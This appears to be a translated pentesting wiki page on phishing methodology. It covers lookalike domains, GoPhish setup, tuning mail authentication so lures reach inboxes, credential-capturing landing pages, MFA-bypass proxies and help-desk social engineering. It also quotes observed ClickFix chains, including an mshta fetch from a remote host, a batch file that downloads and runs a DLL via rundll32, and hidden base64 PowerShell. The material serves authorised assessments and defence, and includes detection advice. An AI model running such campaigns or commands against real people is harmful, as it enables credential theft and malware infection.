# <span class="translation-source-anchor" id="phishing-methodology"></span>钓鱼方法论

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>方法论

1. 侦察受害者
   1. 选择**受害者域名**。
   2. 进行一些基本的网站枚举，**搜索受害者使用的登录门户**，并**决定**要**冒充**哪一个。
   3. 利用一些**开源情报（OSINT）** 来**查找电子邮件地址**。
2. 准备环境
   1. **购买用于钓鱼评估的域名**
   2. **配置电子邮件服务**相关记录（SPF、DMARC、DKIM、rDNS）
   3. 在 VPS 上配置 **gophish**
3. 准备活动
   1. 准备**电子邮件模板**
   2. 准备**用于窃取凭据的网页**
4. 发起活动!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>生成相似域名或购买可信域名

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>域名变体技术

- **关键词**：域名**包含**原始域名中的重要**关键词**（例如 zelster.com-management.com）。<sup>[[1]](#references)</sup>
- **连字符子域名**：将子域名中的**点替换为连字符**（例如 www-zelster.com）。
- **新顶级域名**：使用**新的顶级域名**，域名主体相同（例如 zelster.org）
- **同形异义字符**：将域名中的一个字母**替换**为**外观相似的字母**（例如 zelfser.com）。


{{#ref}}
homograph-attacks.md
{{#endref}}
- **字母换位：** 在域名中**交换两个字母**（例如 zelsetr.com）。
- **单复数变化**：在域名末尾添加或删除“s”（例如 zeltsers.com）。
- **省略：** 从域名中**删除一个**字母（例如 zelser.com）。
- **重复：** 在域名中**重复一个**字母（例如 zeltsser.com）。
- **替换**：类似于同形异义字符，但更容易被察觉。它会替换域名中的一个字母，例如替换为键盘上邻近的字母（如 zektser.com）。
- **添加子域名**：在域名中插入一个**点**（如 ze.lster.com）。
- **插入**：在域名中**插入一个字母**（如 zerltser.com）。
- **缺少点**：将顶级域名追加到域名后面。（如 zelstercom.com）

**自动化工具**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**网站**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>位翻转

由于太阳耀斑、宇宙射线或硬件错误等各种因素，存储或传输中的某些位**可能会自动发生翻转**。

将这一概念**应用于 DNS 请求**时，**DNS 服务器收到的域名**可能与最初请求的域名不同。

例如，域名“windows.com”中的单个位发生变化，就可能将其变为“windnws.com”。

攻击者可能会**利用这一点，注册多个发生位翻转的域名**，使其与受害者的域名相似。他们意图将合法用户重定向到自己的基础设施。

如需了解更多信息，请阅读 [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)。<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>购买可信域名

你可以在 [https://www.expireddomains.net/](https://www.expireddomains.net) 中搜索可供使用的过期域名。\
为了确保你打算购买的过期域名**已经具备良好的 SEO 表现**，可以查询它在以下平台中的分类：

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>发现电子邮件地址

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester)（100% 免费）
- [https://phonebook.cz/](https://phonebook.cz)（100% 免费）
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

为了**发现更多**有效电子邮件地址，或**验证**已发现的地址，你可以尝试对受害者的 SMTP 服务器进行暴力破解。[了解如何在此处验证/发现电子邮件地址](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration)。\
此外，别忘了，如果用户使用**任何 Web 门户访问其邮件**，你可以检查其是否容易受到**用户名暴力破解**攻击，并在可能的情况下利用该漏洞。

## <span class="translation-source-anchor" id="configuring-gophish"></span>配置 GoPhish

### <span class="translation-source-anchor" id="installation"></span>安装

你可以从 [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0) 下载

下载并将其解压到 `/opt/gophish` 中，然后执行 `/opt/gophish/gophish`\
输出中会提供端口 3333 上 admin 用户的密码。因此，访问该端口并使用这些凭据更改 admin 密码。你可能需要将该端口隧道转发到本地：

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>配置

**TLS 证书配置**

在此步骤之前，你应当**已经购买好域名**，并且该域名必须**指向**你正在配置 **gophish** 的 VPS **IP 地址**。

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**邮件配置**

开始安装：`apt-get install postfix`

然后将域名添加到以下文件中：

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

还要修改 `/etc/postfix/main.cf` 中的这些变量：

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

最后，将文件 **`/etc/hostname`** 和 **`/etc/mailname`** 修改为你的域名，然后**重启 VPS。**

现在，创建一个 **DNS A 记录** `mail.<domain>`，使其指向 VPS 的**IP 地址**，并创建一个指向 `mail.<domain>` 的 **DNS MX 记录**

现在来测试发送邮件：

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Gophish 配置**

停止运行 gophish，然后进行配置。\
将 `/opt/gophish/config.json` 修改为如下内容（注意使用 https）：

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**配置 gophish 服务**

为了创建 gophish 服务，使其能够自动启动并作为服务进行管理，你可以创建文件 `/etc/init.d/gophish`，并写入以下内容：

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

通过以下操作完成服务配置并进行检查：

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>配置邮件服务器和域名

### <span class="translation-source-anchor" id="wait--be-legit"></span>耐心等待，遵守规则

域名注册时间越长，被判定为垃圾邮件的可能性就越低。因此，在进行钓鱼评估之前，你应该尽可能多等待一段时间（至少 1 周）。此外，如果你放置一个关于声誉良好行业的页面，获得的声誉会更好。

请注意，即使需要等待一周，你现在也可以完成所有配置。

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>配置反向 DNS（rDNS）记录

设置一条 rDNS（PTR）记录，将 VPS 的 IP 地址解析到域名。

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>发件人策略框架（SPF）记录

你必须**为新域名配置 SPF 记录**。如果你不知道什么是 SPF 记录，请[**阅读此页面**](../../network-services-pentesting/pentesting-smtp/index.html#spf)。

你可以使用 [https://www.spfwizard.net/](https://www.spfwizard.net) 来生成 SPF 策略（使用 VPS 服务器的 IP 地址）

![用于为钓鱼域名生成 SPF 记录的 SPF 向导表单](<../../images/image (1037).png>)

必须在域名的 TXT 记录中设置以下内容：

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>基于域名的消息认证、报告与一致性 (DMARC) 记录

你必须**为新域名配置 DMARC 记录**。如果你不知道什么是 DMARC 记录，请[**阅读此页面**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc)。

你需要创建一条新的 DNS TXT 记录，将主机名指向 `_dmarc.<domain>`，并设置以下内容：

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>域名密钥识别邮件 (DKIM)

你必须**为新域名配置 DKIM**。如果你不知道什么是 DKIM 记录，请[**阅读此页面**](../../network-services-pentesting/pentesting-smtp/index.html#dkim)。

本教程基于：[https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)。<sup>[[5]](#references)</sup>

> [!TIP]
> 你需要将 DKIM 密钥生成的两个 B64 值拼接起来：
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>测试你的电子邮件配置得分

你可以使用 [https://www.mail-tester.com/](https://www.mail-tester.com) 来完成。\
只需访问该页面，并向他们提供的地址发送一封电子邮件：

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

你也可以发送电子邮件至 `check-auth@verifier.port25.com` 来**检查电子邮件配置**，并**阅读响应**（为此，你需要**开放**端口 **25**，并在文件 _/var/mail/root_ 中查看响应， 如果你以 root 用户身份发送电子邮件）。\
检查你是否通过了所有测试：

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

你也可以向自己控制的 Gmail 账号发送**邮件**，并在 Gmail 收件箱中查看**邮件标头**；`dkim=pass` 应出现在 `Authentication-Results` 标头字段中。

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>从 Spamhouse 黑名单中移除

[www.mail-tester.com](https://www.mail-tester.com) 页面可以告知你的域名是否被 Spamhouse 屏蔽。你可以在此申请将你的域名/IP 移除：[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>从 Microsoft 黑名单中移除

你可以通过 [https://sender.office.com/](https://sender.office.com) 申请将你的域名/IP 移除。

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>创建并启动 GoPhish 活动

### <span class="translation-source-anchor" id="sending-profile"></span>发送配置文件

- 设置一个用于**识别**发件人配置文件的名称
- 决定你要使用哪个账户发送钓鱼邮件。建议：_noreply、support、servicedesk、salesforce……_
- 用户名和密码可以留空，但请务必勾选“忽略证书错误”

![创建并启动 GoPhish 活动 - 发送配置：用户名和密码可以留空，但请务必勾选“忽略证书错误”](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> 建议使用“**发送测试邮件**”功能，测试一切是否正常。\
> 我建议将**测试邮件发送到 10 分钟邮箱地址**，以免在测试时被列入黑名单。

### <span class="translation-source-anchor" id="email-template"></span>邮件模板

- 设置一个用于**识别模板的名称**
- 然后填写一个**主题**（不要太奇怪，写一个你觉得普通邮件中可能出现的主题即可）
- 请确保已勾选“**添加跟踪图像**”
- 编写**邮件模板**（你可以像下面的示例一样使用变量）：

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

请注意，**为了提高邮件的可信度**，建议使用客户某封邮件中的签名。建议：

- 向一个**不存在的地址**发送邮件，查看回复中是否包含签名。
- 搜索 info@ex.com、press@ex.com 或 public@ex.com 等**公开邮箱**，向它们发送邮件并等待回复。
- 尝试联系**一些已发现的有效邮箱**并等待回复

![发送配置 - 邮件模板：尝试联系一些已发现的有效邮箱并等待回复](<../../images/image (80).png>)

> [!TIP]
> 邮件模板还允许你**添加要发送的附件**。如果你还想使用特制文件/文档窃取 NTLM 挑战响应，[请阅读此页面](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md)。

### <span class="translation-source-anchor" id="landing-page"></span>登录页面

- 填写一个**名称**
- **编写网页的 HTML 代码**。请注意，你也可以**导入**网页。
- 勾选**捕获提交的数据**和**捕获密码**
- 设置**重定向**

![邮件模板 - 登录页面：勾选“捕获提交的数据”和“捕获密码”](<../../images/image (826).png>)

> [!TIP]
> 通常你需要修改页面的 HTML 代码，并在本地进行一些测试（也许可以使用 Apache 服务器），**直到效果符合你的预期。** 然后，将 HTML 代码填写到文本框中。\
> 请注意，如果你需要为 HTML **使用一些静态资源**（例如 CSS 和 JS 页面），可以将它们保存在 _**/opt/gophish/static/endpoint**_ 然后通过 _**/static/\<filename>**_ 访问它们

> [!TIP]
> 对于重定向，你可以将**用户重定向到受害者合法的主页**，或者例如将他们重定向到 _/static/migration.html_， 添加一个**旋转加载图标（**[**https://loading.io/**](https://loading.io)**），等待 5 秒，然后提示操作已成功**。

### <span class="translation-source-anchor" id="users--groups"></span>用户和群组

- 设置名称
- **导入数据**（请注意，要使用示例模板，您需要每位用户的名字、姓氏和电子邮件地址）

![登录页面 - 用户和群组：导入数据（请注意，要使用示例模板，您需要每位用户的名字、姓氏和电子邮件地址）](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>活动

最后，创建一个活动，选择名称、电子邮件模板、登录页面、URL、发送配置文件和群组。请注意，URL 将是发送给受害者的链接

请注意，**发送配置文件可用于发送测试邮件，以查看最终的钓鱼邮件效果**：

![用户和群组 - 活动：请注意，发送配置文件可用于发送测试邮件，以查看最终的钓鱼邮件效果](<../../images/image (192).png>)

一切准备就绪后，只需启动活动!

## <span class="translation-source-anchor" id="website-cloning"></span>网站克隆

如果您因任何原因想要克隆网站，请查看以下页面：


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>C2 门控的受感染网站证书修复诱饵

在合法网站中注入的 JavaScript 可以将水坑式诱饵限制为 Windows 访客和目标主机，然后轮询操作者端点，再替换页面。在观察到的一种流程中，`GET /image-check?t=<datetime>`服务器通过 IP 和地理位置筛选访客：**HTTP 200 会显示真实页面**，而未收到响应则会以本地化的虚假 Chrome 证书警告替换页面。这是客户端页面替换，并非浏览器 TLS 错误；C2 不可用时会显示诱饵，因此检查失败不会让页面保持原样。<sup>[[16]](#references)</sup>

警告中的**安装证书**按钮会发送包含 `window.location.href` 的 JSON，并通过 `POST /report-url` 发起 MSI 下载。安装程序仍需用户运行。执行后，后门会发送 `/register-ip`；之后访问该主机时，服务器便可返回正常页面响应。这三个请求分别体现访客筛选、点击和执行；仅有下载并不能证明安装程序已运行。<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>含后门的文档和文件

在某些钓鱼评估中（主要针对红队），您还需要**发送包含某种后门的文件**（可能是 C2，也可能只是触发身份验证的内容）。\
查看以下页面了解一些示例：


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>钓鱼攻击 MFA

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>通过代理中间人攻击

前一种攻击相当巧妙，因为您伪装成真实网站并收集用户输入的信息。不幸的是，如果用户没有输入正确的密码，或者您伪装的应用程序配置了双因素身份验证（2FA），**这些信息将无法让您冒充被诱骗的用户**。

这时，像 [**evilginx2**](https://github.com/kgretzky/evilginx2) 这样的工具， [**CredSniper**](https://github.com/ustayready/CredSniper) 和 [**muraena**](https://github.com/muraenateam/muraena) 就派上用场了。此工具可以让您发起类似中间人（MitM）的攻击。基本上，攻击按以下方式进行：

1. 您**伪造真实网页的登录**表单。
2. 用户将其**凭据** **发送**到您的伪造页面，工具会将这些凭据发送到真实网页，**并检查凭据是否有效**。
3. 如果帐户配置了**双因素身份验证（2FA）**，中间人攻击页面会要求用户提供验证码；用户**输入**后，工具会将其发送到真实网页。
4. 用户通过身份验证后，作为攻击者的您将**捕获其凭据、双因素身份验证信息、Cookie 以及在工具执行中间人攻击期间每次交互的任何信息**。

### <span class="translation-source-anchor" id="via-vnc"></span>通过 VNC

如果不把受害者**发送到一个外观与原始页面相同的恶意页面**，而是让他进入一个**连接到真实网页的 VNC 会话**，会怎么样？你就能看到他做了什么，窃取密码、使用的 MFA、Cookie……\
你可以使用[**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC)来做到这一点。<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>发现检测行为

显然，判断自己是否已暴露的最佳方法之一，就是**在黑名单中搜索你的域名**。如果域名出现在黑名单中，就说明它不知何故被判定为可疑域名。\
检查你的域名是否出现在任何黑名单中的一个简单方法是使用[https://malwareworld.com/](https://malwareworld.com)

不过，还有其他方法可以判断受害者是否在**主动搜寻现实中可疑的网络钓鱼活动**，详见：


{{#ref}}
detecting-phising.md
{{#endref}}

你可以**购买一个名称非常相似的域名**，与受害者的域名相似，**和/或为**你控制的域名的**子域名**生成证书，**其中包含**受害者域名的**关键词**。如果**受害者**与这些域名发生任何形式的**DNS 或 HTTP 交互**，你就会知道**他正在主动搜寻**可疑域名，因此你需要尽可能隐蔽。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>评估网络钓鱼效果

使用[**Phishious** ](https://github.com/Rices/Phishious)评估你的邮件会进入垃圾邮件文件夹、被拦截，还是成功送达。

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>高接触式身份入侵（服务台 MFA 重置）

现代入侵行动越来越多地完全跳过邮件诱饵，转而**直接针对服务台／身份恢复流程**来绕过 MFA。这种攻击完全采用“就地取材”的方式：操作人员一旦获得有效凭据，就会利用内置管理工具进行横向移动——无需恶意软件。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>攻击流程
1. 侦察受害者 
   * 从 LinkedIn、数据泄露事件、公开的 GitHub 等渠道收集个人和企业信息。  
   * 识别高价值身份（高管、IT、财务人员），并查明密码／MFA 重置的**确切服务台流程**。
2. 实时社会工程攻击  
   * 冒充目标，通过电话、Teams 或聊天联系服务台（通常使用**伪造的来电显示**或**克隆的声音**）。  
   * 提供此前收集的个人身份信息，以通过基于知识的身份验证。  
   * 说服客服人员**重置 MFA 密钥**，或对已登记的手机号码执行**SIM 卡交换**。
3. 获得访问权限后的立即行动（真实案例中通常在 ≤60 分钟内）  
   * 通过任意 Web SSO 门户建立立足点。  
   * 使用内置工具枚举 AD / AzureAD（不投放二进制文件）：
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * 使用 **WMI**、**PsExec** 或已在环境中列入允许名单的合法 **RMM** 代理进行横向移动。

### <span class="translation-source-anchor" id="detection--mitigation"></span>检测与缓解
* 将服务台身份恢复视为**特权操作**——要求进行增强身份验证并获得经理批准。
* 部署 **身份威胁检测与响应（ITDR）** / **用户与实体行为分析（UEBA）** 规则，在以下情况触发警报：  
  * MFA 方式发生变更，且从新设备 / 地理位置进行身份验证。  
  * 同一主体权限立即提升（用户 → 管理员）。  
* 记录服务台通话，并在执行任何重置前，强制**回拨至已登记的号码**。
* 实施**即时（JIT）/ 特权访问**，确保刚重置的账户**不会**自动继承高权限令牌。

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>大规模欺骗：SEO 投毒与“ClickFix”攻击活动
普通攻击团伙通过大规模攻击来抵消高接触式行动的成本，将**搜索引擎和广告网络变成投递渠道**。<sup>[[6]](#references)</sup>

1. **SEO 投毒 / 恶意广告**会将诸如 `chromium-update[.]site` 这样的虚假结果推到搜索广告的顶部。
2. 受害者会下载一个小型**第一阶段加载器**（通常是 JS/HTA/ISO）。Unit 42 观察到的示例：
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. 加载器会窃取浏览器 Cookie 和凭据数据库，然后下载一个**隐蔽加载器**，由它决定是否部署以下内容——决定过程为*实时*进行：
   * RAT（例如 AsyncRAT、RustDesk）
   * 勒索软件 / 擦除器
   * 持久化组件（注册表 Run 键 + 计划任务）

### <span class="translation-source-anchor" id="hardening-tips"></span>强化防护建议
* 拦截新注册的域名，并对*搜索广告*和电子邮件实施**高级 DNS / URL 过滤**。
* 限制软件安装，仅允许已签名的 MSI / Store 软件包，并通过策略禁止执行 `HTA`、`ISO`、`VBS`。
* 监控浏览器启动安装程序的子进程：
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* 搜寻第一阶段加载器经常滥用的 LOLBin（例如 `regsvr32`、`curl`、`mshta`）。

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>通过 TDS 转接劫持下载按钮点击
一些虚假软件下载门户会让可见下载链接的 `href` 指向**真实的** GitHub / 发布页面 URL，但会通过 JavaScript 劫持用户的**首次**交互，并将受害者导入**流量分发系统（TDS）** 链路，而非目标页面。<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

主要特征：
- 该钩子通常在 **捕获阶段**（`true`）于 `document` 上运行，因此会先于网站处理程序触发。
- Chrome 通常使用 `mousedown` 而非 `click`，以确保重定向与有效的**用户手势**关联，并提高绕过弹出窗口拦截器的成功率。
- 有些变体会预先打开 `about:blank` 或合成 `<a target="_blank">` 点击，之后才设置 TDS URL。
- 浏览器端的限制通常保存在 `localStorage` 中，因此**首次点击**可能会跳转到恶意软件，而刷新或重试时则会回退到看似无害的可见链接。
- TDS 可以根据引荐来源、入口域名、地理位置、浏览器/设备指纹、VPN/数据中心检测、点击上下文以及每会话计数器进行筛选，导致分析人员的重放结果并不确定。

防御思路：
- 比较**显示的** `href` 与点击时生成的**实际**导航目标。
- 查找 `document.addEventListener(..., true)` 处理程序，尤其是那些同时调用 `preventDefault()` 和 `stopImmediatePropagation()`，并涉及 `window.open`、`about:blank` 或合成锚点点击的处理程序。
- 如果一批新注册的软件分发域名都加载相同的 CloudFront/JS 阶段，就应将其视为高置信度的 SEO 投毒/TDS 模式。

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>伪造验证页面中的 ClickFix + 外观类似压缩包的 LOLBAS 下载
一些 TDS 分支最终会显示伪造的验证页面（类似 Cloudflare/IUAM），指示受害者运行受信任的 Windows 二进制文件，例如：<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` 会执行响应开头的**HTA/VBScript**，即使 URL 伪装成 `.7z` 压缩包；附加的压缩包数据可能纯属诱饵。
- 后续阶段通常会继续伪装文件类型（用 `.rtf` 伪装 PowerShell、用 `.asar` 伪装 Python、在 ZIP 中塞入填充过的二进制文件），然后转向**手动 PE 映射/内存中执行**。
- 如果你正在响应此类攻击链，请保留**首次成功运行时的网络数据和内存**：后续重放可能只会显示无害的安装程序/SFX 路径，也可能因载荷/密钥释放绑定到原始 TDS 会话而失败。

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>ClickFix DLL 投递手法（伪造 CERT 更新）
* 诱饵：克隆的国家 CERT 公告，其中有一个**更新**按钮，点击后会显示逐步的“修复”说明。受害者会被指示运行一个批处理文件，下载 DLL 并通过 `rundll32` 执行它。<sup>[[12]](#references)</sup>
* 观察到的典型批处理链：
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` 将载荷写入 `%TEMP%`，短暂休眠以掩盖网络抖动，随后 `rundll32` 调用导出的入口点（`notepad`）。
* DLL 会发送主机身份信息信标，并每隔几分钟轮询一次 C2。远程任务以**经过 Base64 编码的 PowerShell**形式到达，在隐藏窗口并绕过执行策略的情况下运行：
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * 这种做法保留了 C2 的灵活性（服务器无需更新 DLL 即可更换任务），同时隐藏控制台窗口。可查找以 `rundll32.exe` 为父进程、同时使用 `-WindowStyle Hidden`、`FromBase64String` 和 `Invoke-Expression` 的 PowerShell 进程。
* 防御人员可以查找符合 `...page.php?tynor=<COMPUTER>sss<USER>` 格式的 HTTP(S) 回连，以及 DLL 加载后每 5 分钟一次的轮询。

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>通过 RTB 投放由展示触发的恶意广告

与需要点击的赞助搜索结果不同，RTB 广告可以在广告创意于网站或应用中呈现时加载第三方 JavaScript。Citizen Lab 观察到广告标签会携带广告标识符调用独立的决策服务器。大多数展示获得了空响应；选定的展示可能会收到 JavaScript。因此，重放期间收到良性响应，并不能证明每位查看者收到的内容都相同。<sup>[[14]](#references)</sup>

这是一种**投放机制**，本身并非漏洞利用：在广告渲染环境中执行 JavaScript，并不会自动安装间谍软件。底层浏览器或操作系统漏洞利用并未披露，因此，单凭广告展示或决策服务器请求，并不能证明设备已感染。有关 RTB 定向投放中的标识符关联，请参阅[威胁建模与身份隔离](../../privacy/threat-modeling-and-identity-separation.md)。<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>AI 增强型网络钓鱼行动
攻击者如今将**大语言模型与语音克隆 API**串联起来，发起完全个性化的诱骗并进行实时互动。

| 层级 | 威胁行为者的使用示例 |
|-------|-----------------------------|
|自动化|生成并发送超过 10 万封电子邮件/短信，采用随机措辞并附带跟踪链接。|
|生成式 AI|制作*一次性*邮件，提及公开的并购信息和社交媒体上的内部笑话；在回拨诈骗中使用深度伪造的 CEO 声音。|
|智能体 AI|自主注册域名、抓取开源情报，并在受害者点击但未提交凭据时编写下一阶段邮件。|

**防御：**  
• 添加**动态横幅**，突出显示由不可信自动化发送的邮件（根据 ARC/DKIM 异常判断）。  
• 针对高风险电话请求，部署**语音生物特征验证口令**。  
• 在安全意识培训中持续模拟 AI 生成的诱骗内容——静态模板已经过时。

另请参阅：利用智能体浏览进行凭据钓鱼：

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

另请参阅：滥用 AI 智能体的本地 CLI 工具和 MCP（用于机密清点与检测）：

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

